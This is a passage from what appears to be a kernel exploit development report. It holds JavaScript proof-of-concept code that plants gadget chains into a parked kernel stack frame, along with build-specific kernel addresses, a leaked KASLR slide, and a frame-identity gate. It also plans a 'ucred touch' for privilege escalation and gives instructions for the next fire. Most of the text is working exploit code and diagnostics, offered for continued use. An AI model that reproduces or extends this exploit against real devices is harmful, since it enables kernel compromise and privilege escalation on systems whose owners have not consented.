      beacon('PLANTDIFF', 'S@0x4b8=' + qb(0x4b8) + '(want ' + wS + ')|changed=' + nd + '|runs=' + (runs.join(',') || 'NONE')
        + '|EXPECT runs=0x0b8-0x3a0(BODY,94q),0x3b8-0x3c0(ENTRY,2q) and NOTHING else'
        + '|ENTRY_cell@0x4e8(must be UNCHANGED)=' + qb(0x4e8) + '(pre=' + qa(0x4e8) + ')');
      beacon('PLANTCELLS', 'BODY[0]@0x0b8=' + qb(0x0b8) + '(want ' + wB0 + ')|BODY[2]@0x0c8=' + qb(0x0c8) + '(want 3f8)'
        + '|BODY[92]@0x398=' + qb(0x398) + '|BODY[93]@0x3a0=' + qb(0x3a0) + '(want S=' + Sva2.toString(16) + ')'
        + '|GAP@0x3a8=' + qb(0x3a8) + '(pre=' + qa(0x3a8) + ')|GAP@0x3b0=' + qb(0x3b0) + '(pre=' + qa(0x3b0) + ')'
        + '|ENTRY[0]@0x3b8=' + qb(0x3b8) + '(want ' + wE0 + ')|ENTRY[1]@0x3c0=' + qb(0x3c0) + '(want C=' + Cva2.toString(16) + ')'
        + '|POST@0x3c8=' + qb(0x3c8) + '(pre=' + qa(0x3c8) + ')');
      flush_beacons();
    }
```

### 3.3 How to read it

1. **Any beacons at all** ⇒ cause **#2 (plant submit panics)** is out.
2. `runs` exactly `0x0b8-0x3a0,0x3b8-0x3c0`, `S@0x4b8` correct, gaps/POST unchanged
   ⇒ **#1 and #3 are out**; delivery is perfect; go to §3.4.
3. `BODY[93]@0x3a0` reading `5a5a5a5a5a5a5a5a`, or `ENTRY[1]@0x3c0` reading `c0c0c0c0c0c0c0c0`
   ⇒ **#1 sub-cause 1 confirmed — that is the panic.** Fix: keep EDIT 4's residue gate; investigate
   why `st(WBUF+off, …)` doesn't land (ordering vs. the socketpair `read`, or `store_rax` reach).
4. No `0x0b8` run ⇒ **#1 sub-cause 2**: `iocW2` is not delivering.
5. `S@0x4b8` wrong ⇒ **#1 sub-cause 3**: the page changed owner between pass 2 and pass 4; move the
   CLEAN gate onto a *fresh* read taken in BATCH3 (one more read submit before the plant).
6. A run longer than its image (e.g. `0x3b8-0x4??`, or `0x0b8` run reaching `0x3a8+`)
   ⇒ **#3 confirmed**, with the overrun length read straight off the run end.

### 3.4 If the probe is clean

Delivery is then proven and the fault is *in execution*. Bisect the body in two more zero-risk
steps by shortening it (the ENTRY/BODY images are still planted into dead stack, so each variant is
read back, not run), then one armed fire with the minimal body:
`G_LEARAX → G_POPRAX SVA_M30 → 11× restore → G_POPRSP SVA` (pure restore + replay, **no ucred
touch**). If that survives, the fault is in the ucred arm (`+0x58`/`+0x60` semantics); if it
panics, it is in the restore/replay itself.

---

## 4. Pristineness validation (deliverable 4, adapted — the frame IS pristine)

Cause (b) is refuted, so no spray/park change is needed. What §1 *does* buy is a much stronger
pre-plant frame validator than the current two-point gate, built entirely from cells BATCH1 already
reads — it costs nothing and turns "wrong-caller / half-formed frame" into a safe MISS forever.

OLD (`poc_run2`):

```js
  const clean = sVal === wantS && sp80 === wantSP80;
```

NEW:

```js
  // FRAME-IDENTITY GATE (WakeFaultRank §1): prove the reclaim is a PRISTINE select()/_cv_wait_sig park before
  // anything is armed. Seven constraints, all byte-derived from 14.22 .text:
  //   [S]      = 0x80e32b24+slide   mi_switch  RA          (0x80e32b1f call sched_switch)
  //   [S+0x80] = 0x80e4710c+slide   sleepq_wait_sig RA     (0x80e47107 call scs)
  //   [S+0x30] = 0x80e472c7+slide   scs resume RA          (0x80e472c2 call sleepq_switch)
  //   [S+0x28] = S+0x78             rbp self-pointer
  //   [S+0x08] == [S+0x60], kernel ptr   rbx=gs:[0]@0x80e4719b == r13=gs:[0]@0x8094c511 == curthread
  //   [S+0x20] == [S+0x58]               r15=wchan@0x80e47191 == r12=cvp@0x8094c51f  => caller IS _cv_wait_sig
  //   [S+0x68] == [S+0x70] == 0          DROP_GIANT count 0 (0x8094c5b1) + unlock_mtx lock_state 0 (0x806cf85d)
  // Non-zero [S+0x68]/[S+0x70] means Giant held or a non-mutex lock class => NOT the select park => skip.
  const SvalG  = (bb(0x34e0) - 0x78n) & 0xffffffffffffffffn;
  const idS30  = bb(0x34e8) === ((0xffffffff80e472c7n + SLIDE) & 0xffffffffffffffffn);
  const idRBP  = bb(0x34e0) === ((SvalG + 0x78n) & 0xffffffffffffffffn);
  const idTD   = bb(0x34c0) === bb(0x3518) && (bb(0x34c0) >> 40n) !== 0n;   // [S+0x08]==[S+0x60], kernel ptr
  const idCV   = bb(0x34d8) === bb(0x3510);                                 // [S+0x20]==[S+0x58] (wchan==cvp)
  const idZ    = bb(0x3520) === 0n && bb(0x3528) === 0n;                    // [S+0x68]/[S+0x70]
  const clean  = sVal === wantS && sp80 === wantSP80 && idS30 && idRBP && idTD && idCV && idZ;
  if (!clean) beacon_sync('FRAMEID', 'S30=' + idS30 + ' RBP=' + idRBP + ' TD=' + idTD + ' CV=' + idCV + ' Z=' + idZ
    + ' | S+0x08=' + bb(0x34c0).toString(16) + ' S+0x60=' + bb(0x3518).toString(16)
    + ' S+0x20=' + bb(0x34d8).toString(16) + ' S+0x58=' + bb(0x3510).toString(16)
    + ' S+0x68=' + bb(0x3520).toString(16) + ' S+0x70=' + bb(0x3528).toString(16));
```

(`bb(0x34c0)` = `[S+0x08]`, `bb(0x34d8)` = `[S+0x20]`, `bb(0x3510)` = `[S+0x58]`,
`bb(0x3518)` = `[S+0x60]`, `bb(0x3520)` = `[S+0x68]`, `bb(0x3528)` = `[S+0x70]`,
`bb(0x34e0)` = `[S+0x28]`, `bb(0x34e8)` = `[S+0x30]` — DST base `S@0x34b8`.)

An optional eighth check, if a cheap extra confirmation is ever wanted:
`[S+0x18]` (DST `0x34d0`) must satisfy `((v − slide) − 0x8402fa40) % 40 == 0` and `< 0x2800`
(`&sleepq_chains_14.00[idx]`, `idx = ((wchan>>8) ^ wchan) & 0xff` from `[S+0x20]`), using the
measured 14.00 data shift of `+0x3710` over the 14.22 ELF VA `0x8402c330`.

---

## 5. Caveats

* Slide-dependence: every `want…` value above is `unslid + SLIDE`; all are already derived from the
  same self-leaked `SLIDE`, and the FRAMEID gate re-confirms it per fire.
* `0x8402c330` (`sleepq_chains`) is a **14.22 data VA**; 14.00 data is shifted `+0x3710` (measured,
  and re-confirmed here by the bucket-index match). `.text` VAs are shift-free.
* The probe's "dead stack" claim rests on the measured post-resume depth of `0x20`
  (`0x808c1900 → 0x80a4ccd0`, deepest touch `S−0x68` = page offset `0x450`). The probe writes
  `0x0b8 … 0x3c7`, i.e. at least `0x88` below that — no overlap.
* `#2` (plant-submit panic) is ranked on absence of evidence, not on a positive mechanism; the probe
  settles it in one fire.
* Nothing here was fired; all claims are either static (`kernel.elf`) or control-flow reads of
  `dce_cap62.js` / `boot.js`.

## 6. Next step (single most decisive)

Apply EDITs 1-6, set `PLANTPROBE = true`, and fire once. It cannot panic: `[S+0x30]` is never
written, so the parked frame is never armed, and no wake is issued. Also grep the existing fire log
for `TRIG_PRE pass=4` / `TRIG_DONE pass=4` — that datum is already captured and narrows #2 for free.
